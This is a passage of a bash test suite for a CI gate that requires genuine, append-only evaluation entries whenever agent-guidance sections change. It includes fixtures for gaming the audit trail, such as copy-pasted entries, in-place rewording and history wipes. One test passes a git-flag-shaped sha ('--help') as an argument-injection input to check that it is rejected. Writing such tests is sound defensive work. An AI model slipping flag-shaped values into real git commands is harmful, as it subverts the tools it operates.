' "$base_manifest" '
---

## 2026-09-04 — heading-one — edit
- Eval: exempt (skipped row)
')
    event23="$TEST_DIR/touch-event-23.json"
    write_event "$base23" "$head23" "$event23"
    assert_touch "$event23" "$dir23" 1 'is insufficient' \
        "guidance touch: exempt (skipped row) fails on a row that is not skipped (row is gap)"

    local dir23b="$root/eval_tbd" base23b head23b event23b
    base23b=$(touch_repo_init eval_tbd "$base_body" "$base_manifest")
    head23b=$(touch_commit "$dir23b" edit '## Heading One
CHANGED body

## Heading Two
untouched body
' "$base_manifest" '
---

## 2026-09-04 — heading-one — edit
- Eval: TBD
')
    event23b="$TEST_DIR/touch-event-23b.json"
    write_event "$base23b" "$head23b" "$event23b"
    assert_touch "$event23b" "$dir23b" 1 'is insufficient' \
        "guidance touch: an Eval: line that is none of the three documented forms is insufficient"

    local skipped_manifest='- id: heading-one
  heading: Heading One
  file: agents-md/base.md
  status: skipped
  reason: fixture is not worth building
  since: 2026-09-04
  bytes: 1

- id: heading-two
  heading: Heading Two
  file: agents-md/base.md
  status: gap
  bytes: 1
'
    local dir23c="$root/exempt_skipped" base23c head23c event23c
    base23c=$(touch_repo_init exempt_skipped "$base_body" "$skipped_manifest")
    head23c=$(touch_commit "$dir23c" edit '## Heading One
CHANGED body

## Heading Two
untouched body
' "$skipped_manifest" '
---

## 2026-09-04 — heading-one — edit
- Eval: exempt (skipped row)
')
    event23c="$TEST_DIR/touch-event-23c.json"
    write_event "$base23c" "$head23c" "$event23c"
    assert_touch "$event23c" "$dir23c" 0 'all have a sufficient' \
        "guidance touch: exempt (skipped row) passes on a row that really is skipped"

    # 24. N8/N3: a "remove"-typed entry with NO Eval: bullet at all still
    #     needs one — "remove" used to bypass Eval validation entirely.
    local dir24="$root/remove_no_eval" base24
    base24=$(touch_repo_init remove_no_eval "$base_body" "$base_manifest")
    local head24
    head24=$(touch_commit "$dir24" remove-section '## Heading One
original body
' "$removed_manifest" '
---

## 2026-09-04 — heading-two — remove
- Motivation: no Eval bullet at all
')
    local event24="$TEST_DIR/touch-event-24.json"
    write_event "$base24" "$head24" "$event24"
    assert_touch "$event24" "$dir24" 1 'no "- Eval:" bullet at all' \
        "guidance touch: a remove-typed entry with no Eval: bullet at all is still insufficient"

    # 25. N4: a head manifest that parses to a non-list (a YAML mapping,
    #     valid YAML but the wrong shape) is a named exit-2 error, per this
    #     function's own comment about what is fatal at head — not silently
    #     treated as an empty manifest.
    local dir25="$root/non_list_manifest" base25
    base25=$(touch_repo_init non_list_manifest "$base_body" "$base_manifest")
    local head25
    head25=$(touch_commit "$dir25" break-manifest "$base_body" 'not_a_list: true
')
    local event25="$TEST_DIR/touch-event-25.json"
    write_event "$base25" "$head25" "$event25"
    assert_touch "$event25" "$dir25" 2 'does not parse to a list' \
        "guidance touch: a head manifest that parses to a non-list is a named exit-2 error"

    # 26. N5: --repo-root at a directory that does not exist names the
    #     directory, not a raw `spawnSync git ENOENT` crash.
    local missing_dir="$root/does-not-exist"
    rm -rf "$missing_dir"
    local out26 rc26=0
    out26=$(GITHUB_EVENT_PATH="$event1" node "$script" --repo-root "$missing_dir" 2>&1) || rc26=$?
    if [[ "$rc26" == 2 ]] && grep -qF -- "$missing_dir" <<<"$out26" && ! grep -qiF -- "ENOENT" <<<"$out26"; then
        pass "guidance touch: --repo-root at a missing directory names the directory, not ENOENT"
    else
        fail "guidance touch: --repo-root at a missing directory should name it without ENOENT — got exit $rc26: $(echo "$out26" | tr '\n' ' ')"
    fi

    # 27. B1: a PR forked BEFORE docs/guidance-impact.md existed at all — the
    #     fork point has agents-md/eval-coverage.yml but no docs/ directory
    #     whatsoever. main advances and adds the impact file; this branch's
    #     head never picks it up. An UNTOUCHED section here must stay exit 0
    #     — the file's absence is moot when nothing needed an entry anyway.
    local dir27="$root/fork_before_impact_file"
    rm -rf "$dir27"
    mkdir -p "$dir27/agents-md/sections"
    git -C "$dir27" init -q >/dev/null
    printf '%s' "$base_body" > "$dir27/agents-md/base.md"
    printf '%s' "$base_manifest" > "$dir27/agents-md/eval-coverage.yml"
    git -C "$dir27" -c user.name=test -c user.email=test@localhost add -A
    git -C "$dir27" -c user.name=test -c user.email=test@localhost commit -q -m fork-before-impact-file
    git -C "$dir27" branch -q head-untouched
    git -C "$dir27" branch -q head-touched

    # main adds the impact file after the fork.
    mkdir -p "$dir27/docs"
    printf '%s' "$impact_stub" > "$dir27/docs/guidance-impact.md"
    git -C "$dir27" -c user.name=test -c user.email=test@localhost add -A
    git -C "$dir27" -c user.name=test -c user.email=test@localhost commit -q -m main-adds-impact-file
    local main27
    main27=$(git -C "$dir27" rev-parse HEAD)

    # head-untouched: an unrelated file changes; no guidance section touched.
    git -C "$dir27" checkout -q head-untouched
    printf 'unrelated\n' > "$dir27/README.md"
    git -C "$dir27" -c user.name=test -c user.email=test@localhost add -A
    git -C "$dir27" -c user.name=test -c user.email=test@localhost commit -q -m unrelated-change
    local head27_untouched
    head27_untouched=$(git -C "$dir27" rev-parse HEAD)
    local event27a="$TEST_DIR/touch-event-27a.json"
    write_event "$main27" "$head27_untouched" "$event27a"
    assert_touch "$event27a" "$dir27" 0 'nothing to require' \
        "guidance touch: B1 a fork-before-impact-file branch with an untouched section stays exit 0"

    # 28. Same fork, but head-touched actually edits Heading One's body — the
    #     impact file's absence now matters, and must be exit 1 (fixable by
    #     merging/rebasing), never exit 2.
    git -C "$dir27" checkout -q head-touched
    printf '%s' '## Heading One
CHANGED body by pr

## Heading Two
untouched body
' > "$dir27/agents-md/base.md"
    git -C "$dir27" -c user.name=test -c user.email=test@localhost add -A
    git -C "$dir27" -c user.name=test -c user.email=test@localhost commit -q -m pr-edit
    local head27_touched
    head27_touched=$(git -C "$dir27" rev-parse HEAD)
    local event27b="$TEST_DIR/touch-event-27b.json"
    write_event "$main27" "$head27_touched" "$event27b"
    assert_touch "$event27b" "$dir27" 1 'merge or rebase onto it' \
        "guidance touch: B1 a fork-before-impact-file branch with a touched section is exit 1 naming the merge remedy"

    # 29. B1: the manifest ITSELF (agents-md/eval-coverage.yml) is absent at
    #     head — a PR whose branch predates the manifest entirely (this
    #     repo's own pre-#119 history is exactly this case). head is
    #     unchanged from the fork point; main later adds both the manifest
    #     and the impact file. The fallback must resolve head's headings
    #     against main's tip manifest and find NOTHING touched — not explode
    #     every pre-existing section into a spurious "create".
    local dir29="$root/pre_manifest_fallback"
    rm -rf "$dir29"
    mkdir -p "$dir29/agents-md/sections"
    git -C "$dir29" init -q >/dev/null
    printf '%s' "$base_body" > "$dir29/agents-md/base.md"
    git -C "$dir29" -c user.name=test -c user.email=test@localhost add -A
    git -C "$dir29" -c user.name=test -c user.email=test@localhost commit -q -m pre-manifest
    local fork29
    fork29=$(git -C "$dir29" rev-parse HEAD)

    mkdir -p "$dir29/docs"
    printf '%s' "$base_manifest" > "$dir29/agents-md/eval-coverage.yml"
    printf '%s' "$impact_stub" > "$dir29/docs/guidance-impact.md"
    git -C "$dir29" -c user.name=test -c user.email=test@localhost add -A
    git -C "$dir29" -c user.name=test -c user.email=test@localhost commit -q -m main-adds-manifest-and-impact-file
    local main29
    main29=$(git -C "$dir29" rev-parse HEAD)

    local event29="$TEST_DIR/touch-event-29.json"
    write_event "$main29" "$fork29" "$event29"
    assert_touch "$event29" "$dir29" 0 'nothing to require' \
        "guidance touch: B1 a manifest missing at head falls back to the base branch tip's copy without treating every untouched pre-existing section as a create"

    # 30. S1: base already has "## 2026-09-04 — heading-one — edit" with a
    #     real result. head edits Heading One's body AGAIN but, instead of
    #     APPENDING a new dated entry, rewrites the SAME entry's Eval: line
    #     in place, keeping its heading (and therefore its date) unchanged.
    #     Both eval lines are independently well-formed "result" lines, so
    #     only append-only structural enforcement — not eval-format checking
    #     — can catch this.
    local dir30="$root/reworded_old_entry"
    rm -rf "$dir30"
    mkdir -p "$dir30/agents-md/sections" "$dir30/docs"
    git -C "$dir30" init -q >/dev/null
    printf '%s' "$base_body" > "$dir30/agents-md/base.md"
    printf '%s' "$base_manifest" > "$dir30/agents-md/eval-coverage.yml"
    printf '%s%s' "$impact_stub" '
---

## 2026-09-04 — heading-one — edit
- Eval: exit 0, section 7.0/8 vs none 4.3/8, n=3, model, report link
' > "$dir30/docs/guidance-impact.md"
    git -C "$dir30" -c user.name=test -c user.email=test@localhost add -A
    git -C "$dir30" -c user.name=test -c user.email=test@localhost commit -q -m base
    local base30
    base30=$(git -C "$dir30" rev-parse HEAD)

    printf '%s' '## Heading One
CHANGED body again

## Heading Two
untouched body
' > "$dir30/agents-md/base.md"
    printf '%s%s' "$impact_stub" '
---

## 2026-09-04 — heading-one — edit
- Eval: exit 0, section 8.0/8 vs none 4.3/8, n=5, model, updated report link
' > "$dir30/docs/guidance-impact.md"
    git -C "$dir30" -c user.name=test -c user.email=test@localhost add -A
    git -C "$dir30" -c user.name=test -c user.email=test@localhost commit -q -m reword-old-entry-in-place
    local head30
    head30=$(git -C "$dir30" rev-parse HEAD)

    local event30="$TEST_DIR/touch-event-30.json"
    write_event "$base30" "$head30" "$event30"
    assert_touch "$event30" "$dir30" 1 'append-only' \
        "guidance touch: S1 rewording an old entry's Eval line in place is rejected, not silently accepted as a new addition"

    # 31. S1: same starting point as #30, but this time a GENUINE new entry
    #     is appended (a fresh date, ahead of the untouched old one) — must
    #     pass.
    local dir31="$root/honest_new_entry_after_old"
    rm -rf "$dir31"
    mkdir -p "$dir31/agents-md/sections" "$dir31/docs"
    git -C "$dir31" init -q >/dev/null
    printf '%s' "$base_body" > "$dir31/agents-md/base.md"
    printf '%s' "$base_manifest" > "$dir31/agents-md/eval-coverage.yml"
    printf '%s%s' "$impact_stub" '
---

## 2026-09-04 — heading-one — edit
- Eval: exit 0, section 7.0/8 vs none 4.3/8, n=3, model, report link
' > "$dir31/docs/guidance-impact.md"
    git -C "$dir31" -c user.name=test -c user.email=test@localhost add -A
    git -C "$dir31" -c user.name=test -c user.email=test@localhost commit -q -m base
    local base31
    base31=$(git -C "$dir31" rev-parse HEAD)

    printf '%s' '## Heading One
CHANGED body again

## Heading Two
untouched body
' > "$dir31/agents-md/base.md"
    printf '%s%s' "$impact_stub" '
---

## 2026-09-05 — heading-one — edit
- Eval: exit 0, section 8.0/8 vs none 4.3/8, n=5, model, updated report link

---

## 2026-09-04 — heading-one — edit
- Eval: exit 0, section 7.0/8 vs none 4.3/8, n=3, model, report link
' > "$dir31/docs/guidance-impact.md"
    git -C "$dir31" -c user.name=test -c user.email=test@localhost add -A
    git -C "$dir31" -c user.name=test -c user.email=test@localhost commit -q -m append-new-entry
    local head31
    head31=$(git -C "$dir31" rev-parse HEAD)

    local event31="$TEST_DIR/touch-event-31.json"
    write_event "$base31" "$head31" "$event31"
    assert_touch "$event31" "$dir31" 0 'all have a sufficient' \
        "guidance touch: S1 an honest new entry appended ahead of an untouched old one passes"

    # 32. S1: a brand-new entry dated before docs/guidance-impact.md's own
    #     documented inception (2026-09-04) is rejected — nothing recorded
    #     here can genuinely predate the file itself.
    local dir32="$root/bad_date_too_old" base32 head32 event32
    base32=$(touch_repo_init bad_date_too_old "$base_body" "$base_manifest")
    head32=$(touch_commit "$dir32" edit '## Heading One
CHANGED body

## Heading Two
untouched body
' "$base_manifest" '
---

## 1999-01-01 — heading-one — edit
- Eval: exit 0, section 7.0/8 vs none 4.3/8, n=3, model, report link
')
    event32="$TEST_DIR/touch-event-32.json"
    write_event "$base32" "$head32" "$event32"
    assert_touch "$event32" "$dir32" 1 'predates docs/guidance-impact.md itself' \
        "guidance touch: S1 an entry dated before the impact file's own inception is rejected"

    # 33. S1: a brand-new entry dated in the future relative to the head
    #     commit's own date is rejected.
    local dir33="$root/bad_date_future" base33 head33 event33
    base33=$(touch_repo_init bad_date_future "$base_body" "$base_manifest")
    head33=$(touch_commit "$dir33" edit '## Heading One
CHANGED body

## Heading Two
untouched body
' "$base_manifest" '
---

## 2099-01-01 — heading-one — edit
- Eval: exit 0, section 7.0/8 vs none 4.3/8, n=3, model, report link
')
    event33="$TEST_DIR/touch-event-33.json"
    write_event "$base33" "$head33" "$event33"
    assert_touch "$event33" "$dir33" 1 'is in the future relative to' \
        "guidance touch: S1 an entry dated in the future relative to the head commit is rejected"

    # 34. S1: a brand-new entry with an impossible calendar date (month 13,
    #     day 45) is rejected — it matches toDatedEntries' own format regex
    #     but is not a real date.
    local dir34="$root/bad_date_impossible" base34 head34 event34
    base34=$(touch_repo_init bad_date_impossible "$base_body" "$base_manifest")
    head34=$(touch_commit "$dir34" edit '## Heading One
CHANGED body

## Heading Two
untouched body
' "$base_manifest" '
---

## 2026-13-45 — heading-one — edit
- Eval: exit 0, section 7.0/8 vs none 4.3/8, n=3, model, report link
')
    event34="$TEST_DIR/touch-event-34.json"
    write_event "$base34" "$head34" "$event34"
    assert_touch "$event34" "$dir34" 1 'is not a real calendar date' \
        "guidance touch: S1 an entry with an impossible calendar date is rejected"

    # 35. S4 (round 2): the remove branch's second check used to accept a
    #     "remove" entry with NO Eval: bullet at all whenever a SIBLING
    #     "remove" entry had one, because classifyEval(null) is "missing",
    #     not "unrecognized" — and only "unrecognized" was excluded. Two
    #     remove entries here: one "Eval: TBD" (present, but unrecognized —
    #     satisfies the FIRST "has some Eval: bullet" check) and one with NO
    #     bullet at all. Neither is sufficient on its own, so together they
    #     must not add up to sufficient either.
    local dir35="$root/remove_missing_eval_with_sibling" base35 head35 event35
    base35=$(touch_repo_init remove_missing_eval_with_sibling "$base_body" "$base_manifest")
    head35=$(touch_commit "$dir35" remove-section '## Heading One
original body
' "$removed_manifest" '
---

## 2026-09-04 — heading-two — remove
- Eval: TBD

## 2026-09-04 — heading-two — remove
- Motivation: no Eval bullet at all
')
    event35="$TEST_DIR/touch-event-35.json"
    write_event "$base35" "$head35" "$event35"
    assert_touch "$event35" "$dir35" 1 'is insufficient' \
        "guidance touch: S4 a remove entry with no Eval bullet is not rescued by a sibling remove entry's unrecognized Eval line"

    # 36. N1: TWO new entries, both typed to something that does not satisfy
    #     an "edit" touch (create AND rejected) — the message must list every
    #     type present, not just the first, and use "an edit", not "a edit".
    local dir36="$root/multiple_wrong_types" base36 head36 event36
    base36=$(touch_repo_init multiple_wrong_types "$base_body" "$base_manifest")
    head36=$(touch_commit "$dir36" edit '## Heading One
CHANGED body

## Heading Two
untouched body
' "$base_manifest" '
---

## 2026-09-04 — heading-one — create
- Eval: exempt (skipped row)

## 2026-09-04 — heading-one — rejected
- Eval: exempt (skipped row)
')
    event36="$TEST_DIR/touch-event-36.json"
    write_event "$base36" "$head36" "$event36"
    assert_touch "$event36" "$dir36" 1 'an edit' \
        "guidance touch: N1 multiple wrongly-typed entries are all listed in the message, with correct grammar (an edit, not a edit)"

    # 37. N5: an event whose base.sha is a git-flag-shaped string ("--help")
    #     used to be handed straight to `git merge-base` as if it were a ref
    #     — git reads it as a FLAG, not a sha, and its own usage text ended
    #     up inside this script's exit-2 message. Rejected up front now,
    #     before either sha ever reaches a git argv.
    local event37="$TEST_DIR/touch-event-37.json"
    printf '{"pull_request": {"base": {"sha": "--help"}, "head": {"sha": "%s"}}}' \
        "1111111111111111111111111111111111111111" > "$event37"
    local out37 rc37=0
    out37=$(GITHUB_EVENT_PATH="$event37" node "$script" --repo-root "$dir36" 2>&1) || rc37=$?
    if [[ "$rc37" == 2 ]] && grep -qiF -- "40-character hex" <<<"$out37" \
            && ! grep -qiF -- "usage: git" <<<"$out37" && ! grep -qiF -- "unknown option" <<<"$out37"; then
        pass "guidance touch: N5 a git-flag-shaped sha is refused before it ever reaches git, not leaked as a usage dump"
    else
        fail "guidance touch: N5 expected exit 2 naming '40-character hex' with no git usage text — got exit $rc37: $(echo "$out37" | tr '\n' ' ')"
    fi

    # 38. N6: classifyEval used to accept ANY Eval: line containing a digit
    #     as a real "result" — "Eval: TBD (PR #122)" (the PR number) and
    #     "Eval: exempt (skipped row) since 2026-09-04" (the date) both carry
    #     a digit while citing no actual measurement. RESULT_PATTERN now
    #     requires an exit code, a score fraction, or a sample size.
    local dir38="$root/digit_but_not_a_result" base38 head38 event38
    base38=$(touch_repo_init digit_but_not_a_result "$base_body" "$base_manifest")
    head38=$(touch_commit "$dir38" edit '## Heading One
CHANGED body

## Heading Two
untouched body
' "$base_manifest" '
---

## 2026-09-04 — heading-one — edit
- Eval: TBD (PR #122)
')
    event38="$TEST_DIR/touch-event-38.json"
    write_event "$base38" "$head38" "$event38"
    assert_touch "$event38" "$dir38" 1 'is insufficient' \
        "guidance touch: N6 a PR-number placeholder like 'TBD (PR #122)' is not mistaken for a real result just because it contains a digit"

    local dir38b="$root/exempt_with_trailing_date" base38b head38b event38b
    base38b=$(touch_repo_init exempt_with_trailing_date "$base_body" "$base_manifest")
    head38b=$(touch_commit "$dir38b" edit '## Heading One
CHANGED body

## Heading Two
untouched body
' "$base_manifest" '
---

## 2026-09-04 — heading-one — edit
- Eval: exempt (skipped row) since 2026-09-04
')
    event38b="$TEST_DIR/touch-event-38b.json"
    write_event "$base38b" "$head38b" "$event38b"
    assert_touch "$event38b" "$dir38b" 1 'is insufficient' \
        "guidance touch: N6 'exempt (skipped row) since <date>' is not the exact exempt form and its trailing date is not mistaken for a real result either"

    # 39. S2: copy-pasting an EXISTING entry byte-for-byte beside a real touch
    #     used to satisfy the gate — addedEntries' count-based diff labels
    #     the pasted duplicate "added" even though it documents nothing new
    #     about THIS PR's own edit. base already has "## 2026-09-04 —
    #     heading-one — edit" with a real result; head edits Heading One's
    #     body AGAIN but, instead of writing a genuine new entry, pastes an
    #     exact copy of the SAME old entry ahead of the untouched original.
    local existing_entry_39='
---

## 2026-09-04 — heading-one — edit
- Eval: exit 0, n=3
'
    local dir39="$root/copy_paste_exploit" base39 head39 event39
    base39=$(touch_repo_init copy_paste_exploit "$base_body" "$base_manifest" "$existing_entry_39")
    head39=$(touch_commit "$dir39" copy-paste-exploit '## Heading One
CHANGED body again

## Heading Two
untouched body
' "$base_manifest" "$existing_entry_39")
    event39="$TEST_DIR/touch-event-39.json"
    write_event "$base39" "$head39" "$event39"
    assert_touch "$event39" "$dir39" 1 'section "heading-one" changed but has no new entry' \
        "guidance touch: S2 copy-pasting an existing entry byte-for-byte beside a real touch is not accepted as a new one"

    # 40. S3: appendOnlyViolation used to compare only heading + Eval: line,
    #     so rewriting an OLD entry's Motivation/Change/Outcome in place —
    #     while leaving its Eval: line byte-identical — passed undetected.
    #     base has heading-two's own entry (untouched by this diff) plus
    #     everything heading-one's real touch needs; head satisfies
    #     heading-one's touch with a genuine new entry, but ALSO rewrites
    #     heading-two's Motivation/Change/Outcome in place — an append-only
    #     violation that only a full-body compare can catch, since
    #     heading-two is not in `touched` at all and checkEntries never looks
    #     at it.
    local dir40="$root/sneaky_reword_untouched"
    rm -rf "$dir40"
    mkdir -p "$dir40/agents-md/sections" "$dir40/docs"
    git -C "$dir40" init -q >/dev/null
    printf '%s' "$base_body" > "$dir40/agents-md/base.md"
    printf '%s' "$base_manifest" > "$dir40/agents-md/eval-coverage.yml"
    printf '%s%s' "$impact_stub" '
---

## 2026-09-04 — heading-two — edit
- Motivation: the original motivation
- Change: the original change
- Eval: exit 0, n=3
- Outcome: merged 2026-09-04
' > "$dir40/docs/guidance-impact.md"
    git -C "$dir40" -c user.name=test -c user.email=test@localhost add -A
    git -C "$dir40" -c user.name=test -c user.email=test@localhost commit -q -m base
    local base40
    base40=$(git -C "$dir40" rev-parse HEAD)

    printf '%s' '## Heading One
CHANGED body

## Heading Two
untouched body
' > "$dir40/agents-md/base.md"
    printf '%s%s' "$impact_stub" '
---

## 2026-09-05 — heading-one — edit
- Motivation: real touch
- Change: real change
- Eval: exit 0, n=5
- Outcome: merged 2026-09-05

## 2026-09-04 — heading-two — edit
- Motivation: REWRITTEN motivation, not the original
- Change: REWRITTEN change
- Eval: exit 0, n=3
- Outcome: REWRITTEN outcome
' > "$dir40/docs/guidance-impact.md"
    git -C "$dir40" -c user.name=test -c user.email=test@localhost add -A
    git -C "$dir40" -c user.name=test -c user.email=test@localhost commit -q -m real-touch-plus-sneaky-reword
    local head40
    head40=$(git -C "$dir40" rev-parse HEAD)

    local event40="$TEST_DIR/touch-event-40.json"
    write_event "$base40" "$head40" "$event40"
    assert_touch "$event40" "$dir40" 1 'was changed in place' \
        "guidance touch: S3 a body-only reword of an UNTOUCHED entry (Eval: line unchanged) is still an append-only violation"

    # 41. S3: appendOnlyViolation used to run only when touched.length > 0 —
    #     main() returned "nothing to require" before ever loading the impact
    #     file's own entries, so a PR that touches NO guidance section at all
    #     could silently wipe the whole entry history back to the boilerplate
    #     stub.
    local dir41="$root/wipe_history_no_touch"
    rm -rf "$dir41"
    mkdir -p "$dir41/agents-md/sections" "$dir41/docs"
    git -C "$dir41" init -q >/dev/null
    printf '%s' "$base_body" > "$dir41/agents-md/base.md"
    printf '%s' "$base_manifest" > "$dir41/agents-md/eval-coverage.yml"
    printf '%s%s' "$impact_stub" '
---

## 2026-09-04 — heading-one — edit
- Eval: exit 0, n=3
' > "$dir41/docs/guidance-impact.md"
    git -C "$dir41" -c user.name=test -c user.email=test@localhost add -A
    git -C "$dir41" -c user.name=test -c user.email=test@localhost commit -q -m base
    local base41
    base41=$(git -C "$dir41" rev-parse HEAD)

    printf '%s' "$impact_stub" > "$dir41/docs/guidance-impact.md"
    git -C "$dir41" -c user.name=test -c user.email=test@localhost add -A
    git -C "$dir41" -c user.name=test -c user.email=test@localhost commit -q -m wipe-history-no-section-touched
    local head41
    head41=$(git -C "$dir41" rev-parse HEAD)

    local event41="$TEST_DIR/touch-event-41.json"
    write_event "$base41" "$head41" "$event41"
    local out41 rc41=0
    out41=$(GITHUB_EVENT_PATH="$event41" node "$script" --repo-root "$dir41" 2>&1) || rc41=$?
    # N2: the message must not claim the gate enforces ORDER. It stopped
    # doing so at S4 (multiset membership, so a merge may legitimately
    # re-sort the file), and a message still saying entries are "never
    # removed or reordered" sends the reader looking for a re-ordering rule
    # that no longer exists — and, worse, invites someone to add one back.
    if [[ "$rc41" == 1 ]] && grep -qF -- 'fewer dated entr' <<<"$out41" \
            && grep -qF -- 'never removed or changed in place' <<<"$out41" \
            && ! grep -qF -- 'reordered' <<<"$out41"; then
        pass "guidance touch: S3 a PR that touches no guidance section cannot silently wipe the entry history"
    else
        fail "guidance touch: S3/N2 expected exit 1 naming 'fewer dated entr' and 'never removed or changed in place', never 'reordered' — got exit $rc41: $(echo "$out41" | tr '\n' ' ')"
    fi

    # 42. S4: appendOnlyViolation used to require every base entry to survive
    #     as an exact trailing SUFFIX of head's entries — a purely positional
    #     check. A legitimate merge breaks that positioning without editing
    #     anything: this PR appends its own entry for heading-two ahead of an
    #     untouched base entry; main independently lands a newer entry for
    #     heading-one ahead of that SAME untouched entry; merging main in
    #     correctly re-sorts the file newest-first, landing main's entry
    #     above the PR's own (not in the suffix position the old check
    #     demanded) while the untouched entry survives, unchanged, underneath
    #     both. Nothing was edited in place — the file is just correctly
    #     ordered.
    local dir42="$root/merge_reorders_newer_entry"
    rm -rf "$dir42"
    mkdir -p "$dir42/agents-md/sections" "$dir42/docs"
    git -C "$dir42" init -q >/dev/null
    printf '%s' "$base_body" > "$dir42/agents-md/base.md"
    printf '%s' "$base_manifest" > "$dir42/agents-md/eval-coverage.yml"
    printf '%s%s' "$impact_stub" '
---

## 2026-09-04 — heading-two — edit
- Eval: exit 0, n=1
' > "$dir42/docs/guidance-impact.md"
    git -C "$dir42" -c user.name=test -c user.email=test@localhost add -A
    git -C "$dir42" -c user.name=test -c user.email=test@localhost commit -q -m fork

    git -C "$dir42" checkout -q -b pr-branch
    printf '%s' '## Heading One
original body

## Heading Two
PR changed body
' > "$dir42/agents-md/base.md"
    printf '%s%s' "$impact_stub" '
---

## 2026-09-05 — heading-two — edit
- Eval: exit 0, n=2, PR entry

## 2026-09-04 — heading-two — edit
- Eval: exit 0, n=1
' > "$dir42/docs/guidance-impact.md"
    git -C "$dir42" -c user.name=test -c user.email=test@localhost add -A
    git -C "$dir42" -c user.name=test -c user.email=test@localhost commit -q -m pr-edit

    git -C "$dir42" checkout -q -
    printf '%s' '## Heading One
main changed body

## Heading Two
untouched body
' > "$dir42/agents-md/base.md"
    printf '%s%s' "$impact_stub" '
---

## 2026-09-05 — heading-one — edit
- Eval: exit 0, n=9, main entry

## 2026-09-04 — heading-two — edit
- Eval: exit 0, n=1
' > "$dir42/docs/guidance-impact.md"
    git -C "$dir42" -c user.name=test -c user.email=test@localhost add -A
    git -C "$dir42" -c user.name=test -c user.email=test@localhost commit -q -m main-edit
    local main42
    main42=$(git -C "$dir42" rev-parse HEAD)

    git -C "$dir42" checkout -q pr-branch
    git -C "$dir42" -c user.name=test -c user.email=test@localhost merge -q --no-edit -s ours "$main42" -m merge-placeholder
    printf '%s' '## Heading One
main changed body

## Heading Two
PR changed body
' > "$dir42/agents-md/base.md"
    printf '%s%s' "$impact_stub" '
---

## 2026-09-05 — heading-one — edit
- Eval: exit 0, n=9, main entry

## 2026-09-05 — heading-two — edit
- Eval: exit 0, n=2, PR entry

## 2026-09-04 — heading-two — edit
- Eval: exit 0, n=1
' > "$dir42/docs/guidance-impact.md"
    git -C "$dir42" -c user.name=test -c user.email=test@localhost add -A
    git -C "$dir42" -c user.name=test -c user.email=test@localhost commit -q --amend -m merge-resolved
    local merge42
    merge42=$(git -C "$dir42" rev-parse HEAD)

    local event42="$TEST_DIR/touch-event-42.json"
    write_event "$main42" "$merge42" "$event42"
    assert_touch "$event42" "$dir42" 0 'all have a sufficient' \
        "guidance touch: S4 a legitimate merge that re-sorts a newer base entry ahead of the PR's own is not a false append-only violation"

    # 43. B1 (round 4): the fallback's APPROXIMATE (nearest-heading) pass is
    #     gone — deleted, not tuned. A tip row that the EXACT pass cannot
    #     resolve at a sha where the manifest is absent is now exit 2 naming
    #     the row, the sha and the merge remedy, because every guess the
    #     approximate pass made was wrong in a way that wrote something false
    #     into the audit trail (a manufactured "remove", a wholesale rewrite
    #     waved through, crossed rename assignments). Tests #43a-#43g below
    #     are the four fixtures that measured those, plus this one.
    #
    #     Here: a rename PLUS a body edit on a branch that forked before the
    #     manifest existed. Both fork commits lack agents-md/eval-coverage.yml
    #     entirely; only main (the base tip) has it, plus
    #     docs/guidance-impact.md, which the head branch ALSO picks up on its
    #     own. Round 3 answered this with an approximate match and an "edit"
    #     demand; round 4 answers it with exit 2 — the row cannot be resolved
    #     at head by heading text, and merging the base branch (which brings
    #     the manifest with it) is the cheap, correct, unambiguous fix.
    local dir43="$root/fallback_rename_and_edit"
    rm -rf "$dir43"
    mkdir -p "$dir43/agents-md/sections"
    git -C "$dir43" init -q >/dev/null
    printf '%s' '## Heading One
original body

## Heading Two
untouched body
' > "$dir43/agents-md/base.md"
    git -C "$dir43" -c user.name=test -c user.email=test@localhost add -A
    git -C "$dir43" -c user.name=test -c user.email=test@localhost commit -q -m fork-before-manifest
    git -C "$dir43" branch -q head-branch

    mkdir -p "$dir43/docs"
    printf '%s' "$base_manifest" > "$dir43/agents-md/eval-coverage.yml"
    printf '%s' "$impact_stub" > "$dir43/docs/guidance-impact.md"
    git -C "$dir43" -c user.name=test -c user.email=test@localhost add -A
    git -C "$dir43" -c user.name=test -c user.email=test@localhost commit -q -m main-adds-manifest-and-impact
    local main43
    main43=$(git -C "$dir43" rev-parse HEAD)

    git -C "$dir43" checkout -q head-branch
    printf '%s' '## Heading One Renamed
CHANGED body by pr

## Heading Two
untouched body
' > "$dir43/agents-md/base.md"
    mkdir -p "$dir43/docs"
    printf '%s' "$impact_stub" > "$dir43/docs/guidance-impact.md"
    git -C "$dir43" -c user.name=test -c user.email=test@localhost add -A
    git -C "$dir43" -c user.name=test -c user.email=test@localhost commit -q -m rename-and-edit-no-entry
    local head43_no_entry
    head43_no_entry=$(git -C "$dir43" rev-parse HEAD)

    local event43a="$TEST_DIR/touch-event-43a.json"
    write_event "$main43" "$head43_no_entry" "$event43a"
    local out43a rc43a=0
    out43a=$(GITHUB_EVENT_PATH="$event43a" node "$script" --repo-root "$dir43" 2>&1) || rc43a=$?
    if [[ "$rc43a" == 2 ]] \
            && grep -qF -- 'section "heading-one" could not be matched by heading there' <<<"$out43a" \
            && grep -qF -- "$head43_no_entry" <<<"$out43a" \
            && grep -qF -- 'merge or rebase onto the base branch to pick up the manifest' <<<"$out43a" \
            && ! grep -qF -- 'remove' <<<"$out43a"; then
        pass "guidance touch: B1 a rename plus body edit on a pre-manifest fork is exit 2 naming the row, the sha and the merge remedy — never a guessed match"
    else
        fail "guidance touch: B1 expected exit 2 naming the row id, the head sha and the merge remedy, with no 'remove' — got exit $rc43a: $(echo "$out43a" | tr '\n' ' ')"
    fi

    # 43b. The SAME fork with a correct "edit" entry already written: still
    #      exit 2. The row is unresolvable at head whatever the impact file
    #      says, so the entry cannot rescue it — the remedy is the merge, and
    #      an entry written against a guessed identity is exactly what the
    #      approximate pass used to accept.
    printf '%s%s' "$impact_stub" '
---

## 2026-09-04 — heading-one — edit
- Eval: exit 0, n=3
' > "$dir43/docs/guidance-impact.md"
    git -C "$dir43" -c user.name=test -c user.email=test@localhost add -A
    git -C "$dir43" -c user.name=test -c user.email=test@localhost commit -q -m rename-and-edit-with-entry
    local head43_with_entry
    head43_with_entry=$(git -C "$dir43" rev-parse HEAD)

    local event43b="$TEST_DIR/touch-event-43b.json"
    write_event "$main43" "$head43_with_entry" "$event43b"
    assert_touch "$event43b" "$dir43" 2 'could not be matched by heading there' \
        "guidance touch: B1 an entry written for the guessed id does not rescue an unresolvable row — still exit 2"

    # A three-row manifest for the fallback fixtures below, which need more
    # than one heading in play to show a greedy nearest-heading pass stealing
    # or crossing assignments.
    local abg_manifest='- id: alpha
  heading: Alpha
  file: agents-md/base.md
  status: gap
  bytes: 1

